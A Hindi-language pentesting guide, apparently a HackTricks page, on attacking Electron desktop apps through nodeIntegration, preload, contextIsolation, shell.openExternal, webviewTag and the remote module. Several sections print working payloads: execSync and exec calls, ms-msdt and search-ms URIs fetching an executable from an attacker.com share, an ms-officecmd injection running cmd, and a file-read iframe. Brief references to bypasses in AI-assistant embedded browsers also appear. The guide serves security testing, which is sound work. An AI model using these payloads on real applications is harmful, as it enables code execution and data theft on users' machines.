# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Electron डेस्कटॉप ऐप्स

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>परिचय

Electron, विशेषाधिकार-प्राप्त **Node.js** मुख्य प्रोसेस को **Chromium** रेंडरर प्रोसेस के साथ जोड़ता है। Electron वेब ब्राउज़र नहीं है: एप्लिकेशन कोड जानबूझकर फ़ाइल सिस्टम और शेल तक पहुँच जैसी क्षमताएँ उपलब्ध करा सकता है, इसलिए अविश्वसनीय सामग्री लोड करते समय सामान्य वेबसाइट की तुलना में अधिक सख़्त सुरक्षा-सीमाएँ निर्धारित करनी पड़ती हैं।<sup>[[21]](#references)</sup>

Electron एप्लिकेशन कोड आम तौर पर `.asar` आर्काइव में पैकेज किया जाता है। स्रोत कोड की समीक्षा करने से पहले इसे एक्सट्रैक्ट करें:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

एप्लिकेशन का `package.json` उसका मुख्य प्रवेश बिंदु निर्दिष्ट करता है। यह फ़ाइल आम तौर पर renderer विंडो बनाती है और उनकी सुरक्षा-संवेदनशील `webPreferences` सेट करती है।

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron में दो प्रमुख प्रकार के प्रोसेस होते हैं:

- Main Process (जिसे NodeJS तक पूरी पहुँच होती है)
- Renderer Process (सुरक्षा कारणों से जिसकी NodeJS तक पहुँच सीमित होनी चाहिए)

![Electron डेस्कटॉप ऐप्स - परिचय: Renderer Process (सुरक्षा कारणों से जिसकी NodeJS तक पहुँच सीमित होनी चाहिए)](<../../images/image (182).png>)

एक **renderer process** फ़ाइल लोड करने वाली ब्राउज़र विंडो होगी:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**मुख्य प्रक्रिया** प्रत्येक renderer प्रक्रिया को कॉन्फ़िगर करती है, आमतौर पर `BrowserWindow` बनाते समय। सुरक्षित सेटिंग्स इस संभावना को कम करती हैं कि renderer के compromise होने से native code execution संभव हो जाए, लेकिन वे अविश्वसनीय सामग्री को अपने आप सुरक्षित नहीं बनातीं।<sup>[[21]](#references)[[22]](#references)</sup>

कम-से-कम इन renderer प्राथमिकताओं की समीक्षा करें:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** डिफ़ॉल्ट रूप से `false` होता है। इसे सक्षम करने से renderer के JavaScript को Node.js APIs तक पहुँच मिलती है और उस renderer का sandbox भी निष्क्रिय हो जाता है।
- **`contextIsolation`** डिफ़ॉल्ट रूप से `true` होता है। यह पेज के JavaScript context को preload scripts और Electron के आंतरिक घटकों द्वारा उपयोग किए जाने वाले context से अलग रखता है।
- **`preload`** के लिए कोई डिफ़ॉल्ट path नहीं होता। कॉन्फ़िगर की गई preload script पेज की scripts से पहले चलती है और `contextBridge` के माध्यम से सीमित दायरे वाले APIs उपलब्ध करा सकती है।
- **`sandbox`** Electron 20 से डिफ़ॉल्ट रूप से `true` होता है। यह operating-system संसाधनों तक renderer की पहुँच सीमित करता है; `nodeIntegration: true` सेट करने से यह निष्क्रिय हो जाता है।
- **`nodeIntegrationInWorker`** डिफ़ॉल्ट रूप से `false` होता है और Web Workers में Node.js integration को नियंत्रित करता है।
- **`nodeIntegrationInSubFrames`** डिफ़ॉल्ट रूप से `false` होता है।
  - यदि **`nodeIntegration`** **सक्षम** है, तो इससे Electron application के भीतर **iframes में लोड किए गए** वेब पेजों में **Node.js APIs** का उपयोग संभव होगा।
  - यदि **`nodeIntegration`** **निष्क्रिय** है, तो preloads iframe में लोड होंगे

कॉन्फ़िगरेशन का उदाहरण:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

[यहाँ](https://7as.es/electron/nodeIntegration_rce.txt) से कुछ **RCE payloads**:<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>एम्बेड किए गए प्रीव्यू में पॉपअप का प्रबंधन

जब कोई Electron ऐप स्क्रिप्ट चलाने योग्य HTML एम्बेड करता है और केवल प्रीव्यू में `window.open` को पैच करता है, तब नया बनाया गया चाइल्ड फ़्रेम फिर भी बिना संशोधन वाला पॉपअप API उपलब्ध करा सकता है। रिपोर्ट किए गए ChatGPT Classic क्लाइंट में, इस कॉल ने उपयोगकर्ता के किसी जेस्चर के बिना पॉपअप खोल दिया। यह व्यवहार उस क्लाइंट के लिए विशिष्ट था, और बाद में प्रीव्यू में इसे ठीक कर दिया गया। सैंडबॉक्स की पूर्वापेक्षाओं और उदाहरण के लिए [चाइल्ड-फ़्रेम पॉपअप तकनीक](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) देखें।<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>ट्रैफ़िक कैप्चर करें

start-main कॉन्फ़िगरेशन को संशोधित करें और प्रॉक्सी का उपयोग जोड़ें, जैसे:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>REA के साथ ASAR से native कोड तक की सीमा का स्थैतिक विश्लेषण

**REA** किसी ASAR या निकाली गई application directory को उसका JavaScript bootstrap चलाए बिना पढ़ सकता है। इसका application graph package entry points, bundled modules, `BrowserWindow` और preload settings, `contextBridge` members, IPC registrations, native add-on requests और source-map identities दर्ज करता है। इससे renderer को उपलब्ध कराई गई किसी क्षमता को privileged main-process handler तक ट्रेस करने के लिए शुरुआती बिंदु मिलता है।<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

किसी शाब्दिक feature string के लिए, पूरा Evidence रिकॉर्ड `application` के रूप में पास करें और seed को लक्ष्य में देखे गए किसी seed से बदलें:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

यही `trace_application_feature` workflow किसी देखे गए literal API member, IPC channel या module को seed के रूप में भी स्वीकार करता है। लौटाए गए source locations के आधार पर परिणामी handler path, validation candidates और native handoff की जाँच करें। renderer का `invoke` केवल उसी सटीक literal channel पर मौजूद एक ही अद्वितीय `ipcMain.handle`/`handleOnce` candidate से जुड़ता है; इसी तरह `send` के लिए एक ही अद्वितीय `ipcMain.on`/`once`/`addListener` candidate आवश्यक है। Dynamic या duplicate handlers अनिर्णीत रहते हैं। अनुरोधित `.node` member को सत्यापित native export न मानें; यह निष्कर्ष निकालने से पहले मेल खाने वाले Hopper/Ghidra Evidence का artifact digest एक ही होना चाहिए। Static reachability से यह भी सिद्ध नहीं होता कि वह path निष्पादित हुआ था।<sup>[[24]](#references)[[25]](#references)</sup>

renderer से main तक की trust boundary और handler validation के लिए, [IPC के माध्यम से Electron contextIsolation RCE](electron-contextisolation-rce-via-ipc.md) देखें।

provider से जुड़े native follow-up के लिए, [Reversing Tools और बुनियादी विधियाँ](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea) देखें।

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Electron auto-update का attack surface

release-feed की अखंडता, rollback, signed-channel से जुड़ी उलझन और staging-file TOCTOU के लिए, [Electron auto-update की trust boundaries](electron-auto-update-trust-boundaries.md) देखें।

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron में Local Code Injection

इंस्टॉल किए गए app पर local write या instrumentation access होने पर, ASAR/main-process और V8 snapshot paths तथा OS-specific links के लिए [Electron में local code injection और snapshot tampering](electron-local-code-injection-and-snapshot-tampering.md) देखें।

## RCE: XSS + nodeIntegration

यदि **nodeIntegration** को **on** पर सेट किया गया है, तो web page का JavaScript केवल `require()` को call करके Node.js की सुविधाओं का आसानी से उपयोग कर सकता है। उदाहरण के लिए, Windows पर calc application निष्पादित करने का तरीका यह है:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

इस सेटिंग में निर्दिष्ट script, renderer में अन्य scripts से पहले ल**ोड होती है**, इसलिए इसे **Node APIs तक असीमित पहुँच** होती है:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

इसलिए, स्क्रिप्ट पेजों पर node-features उपलब्ध करा सकती है:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **यदि `contextIsolation` चालू है, तो यह काम नहीं करेगा**

## RCE: XSS + contextIsolation

_**contextIsolation**_ **वेब पेज की स्क्रिप्ट और Electron के आंतरिक JavaScript कोड के बीच अलग-अलग संदर्भ** बनाता है, ताकि एक संदर्भ में JavaScript का निष्पादन दूसरे को प्रभावित न करे। RCE की संभावना समाप्त करने के लिए यह सुविधा आवश्यक है।

यदि संदर्भ अलग-अलग नहीं हैं, तो हमलावर:

1. **renderer में मनमाना JavaScript निष्पादित** कर सकता है (XSS या बाहरी साइटों पर नेविगेशन के माध्यम से)
2. preload या Electron के आंतरिक कोड में इस्तेमाल होने वाली **अंतर्निहित विधि को अपने फ़ंक्शन से ओवरराइट** कर सकता है
3. **ओवरराइट किए गए फ़ंक्शन** के उपयोग को **ट्रिगर** कर सकता है
4. RCE हासिल कर सकता है?

अंतर्निहित विधियों को दो जगहों पर ओवरराइट किया जा सकता है: preload कोड में या Electron के आंतरिक कोड में:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>क्लिक इवेंट को बायपास करना

यदि किसी लिंक पर क्लिक करने पर प्रतिबंध लागू होते हैं, तो आप सामान्य बाएँ क्लिक के बजाय **मध्य क्लिक करके** उन्हें बायपास कर सकते हैं

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>shell.openExternal के ज़रिए RCE

इन उदाहरणों के बारे में अधिक जानकारी के लिए [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) और [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/) देखें<sup>[[8]](#references)[[9]](#references)</sup>

Electron डेस्कटॉप एप्लिकेशन डिप्लॉय करते समय, `nodeIntegration` और `contextIsolation` के लिए सही सेटिंग्स सुनिश्चित करना महत्वपूर्ण है। यह स्थापित है कि इन सेटिंग्स के लागू होने पर, प्रीलोड स्क्रिप्ट या मुख्य प्रोसेस से Electron के नेटिव कोड को लक्षित करने वाले **क्लाइंट-साइड रिमोट कोड एक्ज़ीक्यूशन (RCE)** को प्रभावी ढंग से रोका जा सकता है।

जब कोई उपयोगकर्ता लिंक के साथ इंटरैक्ट करता है या नई विंडो खोलता है, तो विशिष्ट इवेंट लिसनर ट्रिगर होते हैं, जो एप्लिकेशन की सुरक्षा और कार्यक्षमता के लिए महत्वपूर्ण हैं:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

ये listeners अपना **business logic** लागू करने के लिए **डेस्कटॉप एप्लिकेशन द्वारा ओवरराइड किए जाते हैं**। एप्लिकेशन यह जाँचता है कि किसी नेविगेट किए गए लिंक को एप्लिकेशन के भीतर खोला जाए या किसी बाहरी वेब ब्राउज़र में। यह निर्णय आम तौर पर `openInternally` फ़ंक्शन के माध्यम से लिया जाता है। यदि यह फ़ंक्शन `false` लौटाता है, तो इसका अर्थ है कि लिंक को `shell.openExternal` फ़ंक्शन का उपयोग करके बाहरी रूप से खोला जाना चाहिए।

**यहाँ एक सरल pseudocode है:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Electron JS की सुरक्षा संबंधी सर्वोत्तम प्रथाएँ `openExternal` फ़ंक्शन के साथ अविश्वसनीय सामग्री स्वीकार न करने की सलाह देती हैं, क्योंकि विभिन्न प्रोटोकॉल के माध्यम से इससे RCE हो सकता है। ऑपरेटिंग सिस्टम अलग-अलग प्रोटोकॉल का समर्थन करते हैं, जो RCE को ट्रिगर कर सकते हैं। इस विषय पर विस्तृत उदाहरणों और अधिक स्पष्टीकरण के लिए [इस संसाधन](https://positive.security/blog/url-open-rce#windows-10-19042) को देखा जा सकता है, जिसमें इस भेद्यता का लाभ उठाने में सक्षम Windows प्रोटोकॉल के उदाहरण शामिल हैं।<sup>[[10]](#references)</sup>

macos में, `openExternal` फ़ंक्शन का उपयोग `shell.openExternal('file:///System/Applications/Calculator.app')` की तरह मनमाने कमांड चलाने के लिए किया जा सकता है।

**Windows प्रोटोकॉल के एक्सप्लॉइट के उदाहरणों में शामिल हैं:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + असुरक्षित preload IPC + shell.openExternal

इस भेद्यता का विवरण **[इस रिपोर्ट](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)** में मिलता है।<sup>[[11]](#references)</sup>

**webviewTag** एक **अप्रचलित फ़ीचर** है, जो **renderer process** में **NodeJS** के उपयोग की अनुमति देता है। इसे अक्षम कर देना चाहिए, क्योंकि यह preload context के भीतर इस तरह की स्क्रिप्ट लोड करने की अनुमति देता है:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

इसलिए, कोई हमलावर जो किसी मनमाने पेज को लोड कराने में सफल हो, उस टैग का उपयोग करके **कोई मनमानी preload script लोड कर सकता है**।

इसके बाद, इस preload script का दुरुपयोग करके एक **कमज़ोर IPC service (`skype-new-window`)** को कॉल किया गया, जो RCE हासिल करने के लिए **`shell.openExternal`** को कॉल कर रही थी:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>आंतरिक फ़ाइलें पढ़ना: XSS + contextIsolation

**`contextIsolation` को अक्षम करने से स्थानीय फ़ाइलें पढ़ने और उनका डेटा बाहर भेजने के लिए `<iframe>` के समान `<webview>` टैग का उपयोग संभव हो जाता है।** दिया गया उदाहरण दिखाता है कि आंतरिक फ़ाइलों की सामग्री पढ़ने के लिए इस कमजोरी का कैसे फायदा उठाया जाए:<sup>[[2]](#references)</sup>

![RCE: webviewTag + असुरक्षित preload IPC + shell.openExternal - आंतरिक फ़ाइलें पढ़ना: XSS + contextIsolation: contextIsolation को अक्षम करने से टैग का उपयोग संभव होता है, जो , के समान हैं, ... के लिए](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

इसके अलावा, **आंतरिक फ़ाइल पढ़ने** का एक और तरीका बताया गया है, जो एक Electron desktop app में स्थानीय फ़ाइल पढ़ने की गंभीर कमजोरी को उजागर करता है। इसमें application का फायदा उठाने और डेटा बाहर भेजने के लिए एक script inject की जाती है:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + पुराना Chromium**

यदि एप्लिकेशन के साथ बंडल किया गया **Chromium** संस्करण पुराना है और उसमें ज्ञात कमजोरियाँ हैं, तो उसका फायदा उठाकर XSS को RCE में बदलना संभव हो सकता है।<sup>[[20]](#references)</sup>\
आप इस **विस्तृत विवरण** में एक उदाहरण देख सकते हैं: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**आंतरिक URL regex को बायपास करके XSS फ़िशिंग**

यदि आपको XSS मिल जाता है, लेकिन आप **RCE ट्रिगर नहीं कर सकते या आंतरिक फ़ाइलें चुरा नहीं सकते**, तो भी आप **फ़िशिंग के ज़रिए क्रेडेंशियल चुराने** की कोशिश कर सकते हैं।<sup>[[1]](#references)</sup>

सबसे पहले, यह पता लगाने के लिए फ्रंटएंड कोड की जाँच करें कि नया URL खोले जाने पर क्या होता है:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

**`openInternally`** को किया गया कॉल यह तय करता है कि प्लेटफ़ॉर्म का लिंक **डेस्कटॉप विंडो** में खुलेगा या किसी तीसरे पक्ष का संसाधन सिस्टम ब्राउज़र में खुलेगा।

अगर फ़ंक्शन की URL allowlist के regex को बायपास किया जा सकता है—उदाहरण के लिए, क्योंकि hostname में डॉट्स को escape नहीं किया गया था—तो हमलावर XSS का दुरुपयोग करके हमलावर-नियंत्रित इंफ़्रास्ट्रक्चर पर एक विश्वसनीय दिखने वाला क्रेडेंशियल प्रॉम्प्ट खोल सकता है:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://` प्रोटोकॉल

जैसा कि [Electron सुरक्षा गाइड](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols) में बताया गया है, **`file://`** पर चलने वाले पेजों को फ़ाइलों तक व्यापक पहुँच मिलती है। परिणामस्वरूप, **XSS का उपयोग उपयोगकर्ता की मशीन से मनमानी फ़ाइलें लोड करने के लिए किया जा सकता है**। सही ढंग से डिज़ाइन किया गया **कस्टम प्रोटोकॉल** पहुँच को फ़ाइलों के एक विशिष्ट समूह तक सीमित कर सकता है।<sup>[[21]](#references)</sup>

डेस्कटॉप असिस्टेंट प्रीव्यू में worker-context के माध्यम से फ़ाइल-स्कोप को बायपास करने के एक अलग तरीके के लिए, [AI असिस्टेंट के एम्बेडेड ब्राउज़र की ट्रस्ट सीमाएँ](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope) देखें।

## <span class="translation-source-anchor" id="remote-module"></span>Remote मॉड्यूल

Electron Remote मॉड्यूल **renderer प्रक्रियाओं को main प्रक्रिया के APIs तक पहुँचने** देता है, जिससे Electron एप्लिकेशन के भीतर संचार संभव होता है। हालाँकि, इस मॉड्यूल को सक्षम करने से सुरक्षा संबंधी गंभीर जोखिम पैदा होते हैं। यह एप्लिकेशन की attack surface बढ़ाता है, जिससे वह cross-site scripting (XSS) हमलों जैसी कमजोरियों के प्रति अधिक संवेदनशील हो जाता है।

> [!TIP]
> हालाँकि **remote** मॉड्यूल main प्रक्रिया के कुछ APIs को renderer प्रक्रियाओं के लिए उपलब्ध कराता है, केवल इन घटकों का दुरुपयोग करके RCE हासिल करना आसान नहीं है। फिर भी, ये घटक संवेदनशील जानकारी उजागर कर सकते हैं।

> [!WARNING]
> कई ऐप्स जो अब भी remote मॉड्यूल का उपयोग करते हैं, उसे इस तरह इस्तेमाल करते हैं कि renderer प्रक्रिया में **NodeIntegration को सक्षम करना आवश्यक होता है**, जो **सुरक्षा के लिए बहुत बड़ा जोखिम** है।

Electron का बिल्ट-इन `remote` मॉड्यूल पहले deprecated हुआ और फिर हटा दिया गया; जिन एप्लिकेशन को अब भी इसके मॉडल की आवश्यकता है, वे अलग `@electron/remote` पैकेज का उपयोग कर सकते हैं। सुरक्षा और प्रदर्शन पर पड़ने वाले प्रभावों के कारण, अविश्वसनीय renderer प्रक्रियाओं को remote-जैसी क्षमताएँ उपलब्ध कराने से बचें।

`@electron/remote` का उपयोग करने के लिए, पहले इसे **main प्रक्रिया में initialize करना आवश्यक है**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

renderer process तब module से objects import कर सकता है:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

**[ब्लॉग पोस्ट](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** में remote module से प्राप्त **`app`** ऑब्जेक्ट द्वारा उपलब्ध कराए गए कुछ दिलचस्प **functions** का उल्लेख है:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - मौजूदा instance से **बाहर निकलकर** और नया instance **लॉन्च करके** एप्लिकेशन को **पुनः शुरू करता है**। **ऐप अपडेट** या महत्वपूर्ण **स्थिति परिवर्तनों** के लिए उपयोगी है।
- **`app.setAppLogsPath([path])`**  
   - **ऐप लॉग** संग्रहीत करने के लिए एक डायरेक्टरी **निर्धारित करता है** या **बनाता है**। **`app.getPath()`** या **`app.setPath(pathName, newPath)`** का उपयोग करके लॉग **प्राप्त** या **संशोधित** किए जा सकते हैं।
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - वर्तमान executable को किसी निर्दिष्ट **प्रोटोकॉल** के लिए **डिफ़ॉल्ट हैंडलर** के रूप में **पंजीकृत करता है**। आवश्यकता होने पर आप एक **कस्टम पाथ** और **आर्ग्युमेंट्स** दे सकते हैं।
- **`app.setUserTasks(tasks)`**  
   - **Jump List** की **Tasks श्रेणी** में कार्य **जोड़ता है** (Windows पर)। हर कार्य यह नियंत्रित कर सकता है कि ऐप कैसे **लॉन्च होता है** या कौन-से **आर्ग्युमेंट्स** दिए जाते हैं।
- **`app.importCertificate(options, callback)`**  
   - सिस्टम के **सर्टिफ़िकेट स्टोर** में एक **PKCS#12 सर्टिफ़िकेट** **इम्पोर्ट करता है** (केवल Linux पर)। परिणाम को संभालने के लिए एक **कॉलबैक** का उपयोग किया जा सकता है।
- **`app.moveToApplicationsFolder([options])`**  
   - एप्लिकेशन को **Applications फ़ोल्डर** में **ले जाता है** (macOS पर)। यह Mac उपयोगकर्ताओं के लिए **मानक इंस्टॉलेशन** सुनिश्चित करने में मदद करता है।
- **`app.setJumpList(categories)`**  
   - **Windows** पर एक **कस्टम Jump List** **सेट करता है** या **हटाता है**। उपयोगकर्ता को कार्य किस तरह दिखाई दें, इसे व्यवस्थित करने के लिए आप **श्रेणियाँ** निर्दिष्ट कर सकते हैं।
- **`app.setLoginItemSettings(settings)`**  
   - यह **कॉन्फ़िगर करता है** कि **लॉगिन** पर कौन-से **executables** अपने **विकल्पों** के साथ लॉन्च होंगे (केवल macOS और Windows पर)।
  
उदाहरण:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## systemPreferences module

Electron में सिस्टम प्राथमिकताओं तक पहुँचने और **सिस्टम ईवेंट उत्सर्जित करने** के लिए **मुख्य API**। **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault**, और **setUserDefault** जैसी विधियाँ सभी इस मॉड्यूल **का हिस्सा हैं**।

**उपयोग का उदाहरण:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* NSDistributedNotificationCenter का उपयोग करके **मूल macOS सूचनाओं** को **सुनता है**।  
* **macOS Catalina से पहले**, CFNotificationCenterAddObserver को **nil** पास करके **सभी** वितरित नोटिफ़िकेशन पर नज़र रखी जा सकती थी।  
* **Catalina / Big Sur के बाद**, sandboxed ऐप्स अब भी नोटिफ़िकेशन को **नाम के आधार पर** रजिस्टर करके **कई इवेंट्स** (उदाहरण के लिए, **स्क्रीन लॉक/अनलॉक**, **वॉल्यूम माउंट**, **नेटवर्क गतिविधि** आदि) के लिए **सब्सक्राइब** कर सकते हैं।

### **getUserDefault / setUserDefault**

* macOS पर **एप्लिकेशन** या **ग्लोबल** प्राथमिकताएँ संग्रहीत करने वाले **NSUserDefaults** के साथ **इंटरफ़ेस करता है**।
    
* **getUserDefault**, **हाल की फ़ाइल लोकेशन** या **उपयोगकर्ता की भौगोलिक स्थिति** जैसी संवेदनशील जानकारी **प्राप्त** कर सकता है।
    
* **setUserDefault** इन प्राथमिकताओं को **बदल** सकता है, जिससे किसी ऐप का **कॉन्फ़िगरेशन** प्रभावित हो सकता है।
    
* **पुराने Electron संस्करणों** (v8.3.0 से पहले) में, NSUserDefaults का केवल **standard suite** ही **एक्सेस किया जा सकता था**।

## Shell.showItemInFolder

यह फ़ंक्शन दी गई फ़ाइल को फ़ाइल मैनेजर में दिखाता है। प्रभावित प्लेटफ़ॉर्म और संस्करणों पर, इस प्रक्रिया से **फ़ाइल अपने-आप निष्पादित हो सकती थी**।

अधिक जानकारी के लिए [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html) देखें<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>कंटेंट सिक्योरिटी पॉलिसी

Electron ऐप्स में **XSS हमलों को रोकने** के लिए **कंटेंट सिक्योरिटी पॉलिसी (CSP)** होनी चाहिए। **CSP** एक **सुरक्षा मानक** है, जो ब्राउज़र में **अविश्वसनीय कोड** के **निष्पादन** को **रोकने** में मदद करता है।

इसे आम तौर पर **`main.js`** फ़ाइल में या **`index.html`** टेम्पलेट में **meta tag** के भीतर CSP रखकर **कॉन्फ़िगर** किया जाता है।

अधिक जानकारी के लिए देखें:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: Webview CSP + postMessage पर भरोसा + लोकल फ़ाइल लोडिंग (VS Code 1.63)

इस वास्तविक हमले की शृंखला ने Visual Studio Code 1.63 (CVE-2021-43908) को प्रभावित किया था। यह दिखाती है कि CSP, postMessage और scheme handlers गलत तरीके से कॉन्फ़िगर होने पर webview में markdown के ज़रिए होने वाले एक XSS को पूर्ण RCE तक कैसे बढ़ाया जा सकता है। सार्वजनिक PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

हमले की शृंखला का अवलोकन
